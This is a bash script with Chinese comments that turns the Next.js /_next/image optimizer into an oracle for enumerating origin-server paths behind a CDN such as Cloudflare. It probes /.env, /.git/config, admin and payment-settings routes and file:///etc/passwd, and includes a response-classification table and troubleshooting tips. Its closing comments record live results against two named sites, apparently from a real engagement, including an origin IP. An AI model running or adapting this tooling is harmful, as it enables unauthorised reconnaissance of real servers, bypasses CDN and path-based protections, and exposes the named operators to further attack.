#!/usr/bin/env bash
# =============================================================================
# Next.js /_next/image 相对路径回源 → 只读「状态码 + 字节数 + 文案」oracle
#   绕过 CDN 边缘（Cloudflare 等）对源站路径存在性做枚举
#
# 适用：Next.js 站点；/_next/image 匿名可达；images.remotePatterns 已锁死
#       （绝对 URL 全 400 not allowed）；images.localPatterns 未限前缀。
#       若 remotePatterns 开放，先按「开放 SSRF」走（价值更高），本条只是残余面。
# =============================================================================
set -u
T="${T:-https://<target-host>}"
ORIGIN_IP="${ORIGIN_IP:-}"          # 可选，源站 IP，用于三方对照
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
O="${O:-/tmp/noi}"; mkdir -p "$O"
HOST=$(printf '%s' "$T" | sed -E 's#^https?://##; s#/.*$##')
C() { curl -sk --noproxy '*' -m 20 -A "$UA" "$@"; }
q() { python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$1" 2>/dev/null \
      || printf '%s' "$1" | sed -e 's#/#%2F#g' -e 's#\?#%3F#g'; }

opt() {   # $1=label $2=已编码 url 参数
  local label="$1" enc="$2" meta code size ct
  meta=$(C -o "$O/b.bin" -w '%{http_code}|%{size_download}|%{content_type}' "$T/_next/image?url=$enc&w=64&q=75")
  code=${meta%%|*}; rest=${meta#*|}; size=${rest%%|*}; ct=${rest#*|}
  printf '%-34s HTTP %-3s size=%-6s ct=%-14s ⇒ %s\n' "$label" "$code" "$size" "${ct:--}" "$(classify "$code" "$size" "$O/b.bin")"
}

classify() {  # $1=code $2=size $3=body-file
  local b; b=$(head -c 90 "$3" 2>/dev/null | tr -d '\0')
  case "$1" in
    200) echo "上游 2xx + image/*（真实图片字节）⇒ 路径存在";;
    404) echo "上游 404 ⇒ 路径不存在";;
    405) echo "上游 405 method not allowed ⇒ 路由存在（本实例校准）";;
    500) echo "上游 3xx/5xx/连接失败（三者不可分；307 locale 重定向也落这里）";;
    400) case "$b" in
           *"isn't a valid image"*)       echo "上游 2xx 但非图片（HTML/JSON/text，body 被丢弃）⇒ 路径存在";;
           *"image type is not allowed"*) echo "上游 2xx 但类型不在 allowlist（svg/avif/xml 等）⇒ 路径存在";;
           *"protocol-relative"*)         echo "请求形态被拒（// 开头），未发起 fetch";;
           *"not allowed"*)               echo "绝对 URL 不在 remotePatterns（该分支不可用）";;
           *"is invalid"*)                echo "非 http(s) scheme";;
           *)                             echo "其他 400（看文案）";;
         esac;;
    *)   echo "其他（看文案）";;
  esac
}

echo '== STEP 0 基线：optimizer 活着，相对路径能取到真图 =='
C -o "$O/home.html" "$T/" >/dev/null 2>&1
grep -oE '/[A-Za-z0-9_./-]+\.(png|jpg|jpeg|webp|ico)' "$O/home.html" 2>/dev/null | sort -u | head -4 > "$O/imgs.txt"
[ -s "$O/imgs.txt" ] || printf '/favicon.ico\n' > "$O/imgs.txt"
while read -r p; do opt "rel $p" "$(q "$p")"; done < "$O/imgs.txt"

echo; echo '== STEP 1 边缘基线（/cdn-cgi/trace 由 CDN 边缘生成） =='
C -o "$O/cf.bin" -w "edge  /cdn-cgi/trace  HTTP %{http_code} size=%{size_download} ct=%{content_type}\n" "$T/cdn-cgi/trace"
head -3 "$O/cf.bin"; echo

echo '== STEP 2 决定性判据：optimizer 侧拿到的是源站响应，而不是边缘的 =='
opt 'opt /cdn-cgi/trace' '%2Fcdn-cgi%2Ftrace'
if [ -n "$ORIGIN_IP" ]; then
  C --resolve "$HOST:443:$ORIGIN_IP" -o "$O/org.bin" \
    -w "origin /cdn-cgi/trace  HTTP %{http_code} size=%{size_download} loc=%{redirect_url}\n" \
    "$T/cdn-cgi/trace"
  head -c 60 "$O/org.bin"; echo
  echo '   → opt 回包 ≡ origin 回包、≠ edge 回包 ⇒ 回源直达源站，绕过 CDN 边缘'
else
  echo '   (未给 ORIGIN_IP，跳过源站直连对照；「opt ≠ edge」仍成立)'
fi

echo; echo '== STEP 3 映射表校准（先校准再用作 oracle，存在档/不存在档必须零交叉） =='
opt '/en（HTML）'              '%2Fen'
opt '/api/zzz-nonexistent-1'   '%2Fapi%2Fzzz-nonexistent-50129'
opt '/.env'                    '%2F.env'
opt '/package.json'            '%2Fpackage.json'
opt '/sitemap.xml'             '%2Fsitemap.xml'
opt '/robots.txt'              '%2Frobots.txt'

echo; echo '== STEP 4 边界：绝对 URL 全灭 ⇒ 只剩同源相对路径 =='
for u in 'https://httpbin.org/image/png' 'http://127.0.0.1:3000/' "https://$HOST/favicon.ico" 'file:///etc/passwd'; do
  opt "$u" "$(q "$u")"
done

echo; echo '== STEP 5 用状态码 oracle 枚举源站路径（换成自己的字典；串行 ≥1s） =='
for p in /admin /admin/overview /api/admin/payment-settings /_next/static/ /login /.env /.git/config; do
  opt "$p" "$(q "$p")"
  sleep 1
done

# =====================================================================
# 判据表（需现场校准；不同 Next.js 版本/上游行为可能不同）
#   200 + image/*                     → 上游 2xx 且是图片        ⇒ 路径存在
#   400 43B "isn't a valid image"     → 上游 2xx 但非图片        ⇒ 路径存在、可匿名读
#   400 54B "image type is not allowed"→ 上游 2xx 类型不在白名单 ⇒ 路径存在
#   400 54B "protocol-relative"       → 请求形态被拒，未 fetch
#   400 30B "not allowed"             → 绝对 URL 不在 remotePatterns
#   400 26B "is invalid"              → 非 http(s) scheme
#   404 57B                           → 上游 404                 ⇒ 路径不存在
#   405 57B                           → 上游 405                 ⇒ 路由存在（24sub 实例新校准）
#   500 57B                           → 上游 3xx/5xx/连接失败（307 重定向也落这里）
#
# 能力边界
#   * 只读状态码/字节数/文案，body 被 image/* 校验丢弃 → 读不到 HTML/JSON/配置内容
#   * 只能打同源相对路径；绝对 URL（外网/内网/自身域）全被 remotePatterns 拦死
#   * 入站仍经 CDN：/_next/image 本身的 WAF/限速照常生效；
#     被绕开的是「按被取路径生效」的规则、源站按路径 ACL 与源站访问日志
#   * 500/57 不可区分 3xx 重定向 / 5xx / 连接失败，需源站 --resolve 或耗时辅助判断
#
# 常见失败原因
#   1) 全 000/超时 → 走了本机代理，漏了 --noproxy '*'
#   2) 任意相对路径都 400/30 → localPatterns 已把前缀限死，只剩该前缀
#   3) 绝对 URL 也 200 图片 → remotePatterns 未收紧，改走开放 SSRF（价值更高）
#   4) 把 500/57 当 404 → 307 locale 重定向也落 500/57
# =====================================================================

# ============================ 实测实例 ============================
# 【实例 B：24sub.com，task#211 / finding 2437，2026-11-11 22:4x UTC，16 发】
#   edge  GET /cdn-cgi/trace                          → 200 / 311B text/plain
#   opt   url=%2Fcdn-cgi%2Ftrace                      → 404 / 57B  {"url" parameter is valid but internal response is invalid}
#   opt   url=%2Ffavicon.ico                          → 200 / 13125B image/x-icon（真实 ICO 魔数）
#   校准：/sitemap.xml → 400/54；/robots.txt → 400/43；随机 api → 404/57；/package.json → 404/57
#   目标：/admin → 500/57（上游 307，与直连 /admin 307 一致）
#         /admin/overview → 500/57
#         /api/admin/payment-settings → 405/57（上游 405，与直连 GET 405/0B 一致）★新增 405 档
#         /_next/static/ → 500/57（尾斜杠 3xx）
#         /.env /.env.local /.git/config /next.config.js → 404/57（源站均不存在）
#   直连对照：经 CF 边缘 GET /.env → 404 / 86977B text/html 软 404
#         ⇒ 边缘对存在/不存在路径返回同形软 404，直连无判别力，oracle 才有增量
#
# 【实例 A：oneplace-platform.com，task#182 / finding 1123】
#   edge  /cdn-cgi/trace → 200/322B text/plain
#   origin --resolve 91.99.228.35 /cdn-cgi/trace → 307/17B location: /en/cdn-cgi/trace
#   opt   url=%2Fcdn-cgi%2Ftrace → 500/57  ⇒ opt≡origin≠edge
#   favicon 200/5238B；logo.png 200/93747B；/en 400/43；/ 与 /admin 与 /login 500/57（locale 307）
#   绝对 URL：httpbin.org / 127.0.0.1:3000 / 自身域名 favicon → 400/30；file:// → 400/26